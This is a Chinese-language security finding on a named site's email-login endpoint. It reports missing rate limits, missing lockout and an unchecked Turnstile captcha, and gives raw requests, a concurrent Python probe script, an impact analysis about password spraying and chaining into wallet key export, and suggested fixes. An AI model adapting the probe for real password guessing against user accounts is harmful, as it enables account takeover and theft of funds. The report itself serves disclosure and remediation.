# predyx /api/auth/email/login 邮箱登录：零频控 + 零锁定 + Turnstile 不校验

## 一句话

`POST /api/auth/email/login` 的三道自动化对抗全部缺失：**没有速率限制、没有失败计数/锁定、
不校验 Turnstile**。任何人对任意邮箱可以十余 rps 持续猜口令，唯一门槛是请求要带白名单 `Origin`。

同站 `register` / `resend-verification` 的 Turnstile 是真校验 —— 所以这不是"站点没配 Turnstile"，
而是**登录端点单独漏挂**，属于端点级风控缺失。

## 前置条件

- 目标 443 可达，零账号、零 Cookie、零 Token。
- 每次请求必须带 `Origin: https://app.predyx.pro`；**缺失直接 403 `CSRF_ORIGIN_REJECTED`**（最常见假阴性）。
- 执行机有平台记录代理/mitm 时：`requests` 设 `trust_env=False`，`curl` 加 `--noproxy '*'`。
- 邮箱一律用自控 / 一次性地址；对真实用户连打等同于骚扰，且会污染判据。

## 0. 基线（必须先做，否则后面的 401 无法解释）

```http
POST /api/auth/email/login HTTP/1.1
Host: app.predyx.pro
Origin: https://app.predyx.pro
Content-Type: application/json

{"email":"canary@example.com","password":"WrongPass!000"}
```

```http
HTTP/1.1 401
Content-Length: 78

{"error":{"code":"INVALID_CREDENTIALS","message":"Invalid email or password"}}
```

关键观察：
- 响应头**没有** `Retry-After`、`X-RateLimit-*`、`RateLimit-*`；
- 响应头**没有** `Set-Cookie`（失败不建会话）；
- 错误体固定 78 字节，与邮箱是否存在无关 → 无账号枚举差异。

## 1. 无账号锁定：同一邮箱 25 连错

固定 `email`，`password` 依次 `WrongPass!000` … `WrongPass!024`，串行 ~1.2s 间隔：

```
n=25, status={401:25}, latency min 491ms / median 622ms / max 2420ms,
any_retry_after=false, any_ratelimit_hdr=false
```

25/25 均为 `401 INVALID_CREDENTIALS`，没有"账号已锁定 / 尝试次数过多"任何话术，
也没有验证码升级 —— **账号级失败计数不存在**。

## 2. 无 IP 级速率限制：并发 + 热连接

```
5 并发 × 5 轮（同邮箱与轮换邮箱混合）: 25/25 401, median 637ms, 无 429 / 无 Retry-After
热连接 5 并发单轮: wall=0.36s → 13.86 req/s, statuses=[401,401,401,401,401], retry_after=[null×5]
```

结论：约 14 rps 的错误口令仍全部进入业务比对，没有连接层或应用层的限速响应。
累计 60+ 次错误口令尝试（25 串行 + 25 并发 + 10 吞吐）无任何限速信号。

## 3. 登录不校验 Turnstile（端点级缺失）

三组对照，唯一变量是 `captchaToken`：

| 请求体 | 结果 |
|---|---|
| 不传 `captchaToken` | 401 `INVALID_CREDENTIALS` |
| `"captchaToken": ""` | 401 `INVALID_CREDENTIALS` |
| `"captchaToken": "forged-000"` | 401 `INVALID_CREDENTIALS` |

三者**完全一致**，从未出现 `CAPTCHA_FAILED` → 登录路径把 captchaToken 当无关字段，
根本没有调用校验逻辑。

同站正对照（证明 Turnstile 在本站是启用的，只是 login 没挂）：

```http
POST /api/auth/email/resend-verification
Origin: https://app.predyx.pro
Content-Type: application/json

{"email":"canary@example.com","captchaToken":"forged-000"}
```

```http
HTTP/1.1 403
{"error":{"code":"CAPTCHA_FAILED","message":"Captcha verification failed"}}
```

缺失/空/null captchaToken → `422 BAD_REQUEST`（连字段都没过）。

判据：**login 侧 401 vs register/resend 侧 403 CAPTCHA_FAILED**，两组必须同时取证，
才能把结论定为"login 端点漏挂"而不是"整站人机校验不可用"。

## 4. 口令侧边界（扩大字典面）

| password 形态 | 结果 | 含义 |
|---|---|---|
| 10240 字节字符串 | 401 `INVALID_CREDENTIALS` | 无长度上限，已进入比对 |
| 含内联 `\u0000` | 401 `INVALID_CREDENTIALS` | 不拒绝 NUL |
| `null` / 数组 / 数字 / 空串 / 7 字符 | 422 `BAD_REQUEST` | 仅做严格类型 + `min(8)` |

只是入参校验，不构成防护；反而说明超长/畸形口令不会在入参层被拦，可用于测试特定哈希实现边界。

## 5. 完整复现脚本

```python
#!/usr/bin/env python3
"""predyx /api/auth/email/login 无限速/无锁定/Turnstile 不校验 判定脚本
用法: python3 predyx_login_no_ratelimit_probe.py --email canary@example.com
"""
import argparse, json, statistics, sys, time
import urllib.request, urllib.error
import concurrent.futures as cf

BASE = "https://app.predyx.pro"
URL = BASE + "/api/auth/email/login"
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 忽略环境代理


def post(payload, timeout=20):
    body = json.dumps(payload).encode()
    req = urllib.request.Request(URL, data=body, method="POST", headers={
        "Host": "app.predyx.pro",
        "Origin": BASE,                 # 缺失 → 403 CSRF_ORIGIN_REJECTED
        "Referer": BASE + "/",
        "Content-Type": "application/json",
        "Accept": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0 Safari/537.36",
        "Connection": "close",
    })
    t0 = time.time()
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.status, dict(r.headers), r.read().decode("utf-8", "replace"), time.time() - t0
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode("utf-8", "replace"), time.time() - t0
    except Exception as e:
        return 0, {}, repr(e), time.time() - t0


def has_ratelimit(h):
    keys = {k.lower() for k in h}
    return any(k.startswith("x-ratelimit") or k == "retry-after" for k in keys)


def summarize(name, results):
    codes, lats, rl, ra, bodies = [], [], False, False, set()
    for st, h, b, dt in results:
        codes.append(st); lats.append(dt * 1000)
        rl = rl or has_ratelimit(h)
        ra = ra or any(k.lower() == "retry-after" for k in h)
        bodies.add(b[:120])
    print(json.dumps({
        "phase": name, "n": len(results),
        "status_counts": {str(c): codes.count(c) for c in sorted(set(codes))},
        "lat_min": round(min(lats)), "lat_med": round(statistics.median(lats)), "lat_max": round(max(lats)),
        "any_retry_after": ra, "any_ratelimit_hdr": rl,
    }, ensure_ascii=False))
    for b in list(bodies)[:3]:
        print("  body:", b)
    return codes, rl, ra


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--email", required=True, help="自控/一次性邮箱")
    ap.add_argument("--n", type=int, default=25)
    ap.add_argument("--conc", type=int, default=5)
    a = ap.parse_args()

    # 0) 基线
    summarize("baseline", [post({"email": a.email, "password": "WrongPass!000"})])

    # 1) 同邮箱串行 n 次 —— 看账号锁定
    seq = []
    for i in range(a.n):
        seq.append(post({"email": a.email, "password": f"WrongPass!{i:03d}"}))
        time.sleep(1.2)
    summarize("sequential-same-email", seq)

    # 2) conc × n 轮并存 —— 看 IP 级限速
    burst = []
    with cf.ThreadPoolExecutor(max_workers=a.conc) as ex:
        for r in range(a.n):
            futs = [ex.submit(post, {"email": a.email, "password": f"Burst!{r}{j}0"})
                    for j in range(a.conc)]
            burst += [f.result() for f in futs]
    summarize("burst-%dx%d" % (a.n, a.conc), burst)

    # 3) captcha 三态对照 —— 看 Turnstile 是否在登录上真校验
    for label, tok in (("captcha-absent", None), ("captcha-empty", ""), ("captcha-forged", "forged-000")):
        p = {"email": a.email, "password": "WrongPass!000"}
        if tok is not None:
            p["captchaToken"] = tok
        summarize(label, [post(p)])

    # 4) 口令边界
    summarize("pw-long10k", [post({"email": a.email, "password": "A" * 10240})])
    summarize("pw-null-byte", [post({"email": a.email, "password": "Abc12345\u0000zz"})])
    summarize("pw-7chars", [post({"email": a.email, "password": "Abc1234"})])

    print("\n判据: 全部 401 + any_ratelimit_hdr=false + any_retry_after=false => 无限速无锁定成立")
    print("      captcha-empty / captcha-forged 同为 401 INVALID_CREDENTIALS => 登录不校验 Turnstile")


if __name__ == "__main__":
    main()
```

（`Connection: close` 便于逐请求观察响应头；如需测吞吐上限，改用 `http.client.HTTPSConnection` 复用连接施加 5 并发，实测可达 ~13.9 rps 全 401。）

## 6. 判据速查

| 观察 | 结论 |
|---|---|
| 基线与 25 连错均 401 `INVALID_CREDENTIALS`，无 429 | 账号级锁定缺失 |
| 5×5 并发无 429、无 `Retry-After`、无 `X-RateLimit-*` | IP/全局速率限制缺失 |
| 热连接 13.9 rps 全 401 | 可持续高速尝试，非仅低频可用 |
| `captchaToken` 空/伪造 → 401（非 `CAPTCHA_FAILED`） | 登录不校验 Turnstile |
| 同站 resend 伪造 token → 403 `CAPTCHA_FAILED` | Turnstile 在站内是启用的，login 漏挂 |
| 错误体固定 78B、无枚举差异 | 不能直接靠响应区分邮箱是否存在 |
| 10KB / 含 NUL 口令 → 401 | 无长度上限，可扩字典面 |

## 7. 常见假阴性 / 失败原因

- **403 `CSRF_ORIGIN_REJECTED`**：漏了 `Origin: https://app.predyx.pro`（或用了代理改写后的 Origin）。这是最常见的一条。
- **403 `CAPTCHA_FAILED`**：打的是 `register` / `resend-verification` 而不是 `login`，路径抄错。
- **422 `BAD_REQUEST`**：口令 <8 字符、或类型不是字符串（`null`/数组/数字）。入参校验不是限速，别误判为"有防护"。
- **000 / 502 / HTML 响应**：走了记录代理或 DNS 被劫持，改直连（`--noproxy '*'` / `trust_env=False`）。
- **401 突然变 200**：说明猜中了——立刻停止，不要继续使用该账号。
- **连续尝试后开始 429**：说明本次实测的前置条件变了（换了 CDN 规则/风控上线），本条在该时点不成立，需重新取证。

## 8. 影响

- 凭据强度验证/密码喷洒无成本上限：对任意已知邮箱可高速枚举口令，命中后即可用正常登录接口取会话。
- 与其他链配合价值高：本案同期存在会话级钱包私钥导出（`/api/wallet/export-key` 仅需 `predyx_session`）——一旦口令喷洒命中，直接升级为托管钱包控制，无需二次认证。
- 唯一的现实缓解是错误响应无枚举差异（不能批量筛邮箱是否注册），但结合外部泄露库/邮箱名单即可绕过。

## 9. 修复方向（给业务方）

- 登录端点接入与 register/resend **同一套 Turnstile 校验**（当前是端点级漏挂，成本极低）；
- 账号级失败计数（如 5 次/15min 递增延迟 + 锁定窗口），键不能只用客户端可控头（XFF 等）；
- IP/设备级限速，并对同一 IP 多邮箱喷洒单独计数；
- 口令入参加上合理长度上限（如 128），拒绝 NUL；
- 失败响应保持统一文案（现状已满足），不要为限速引入可枚举差异。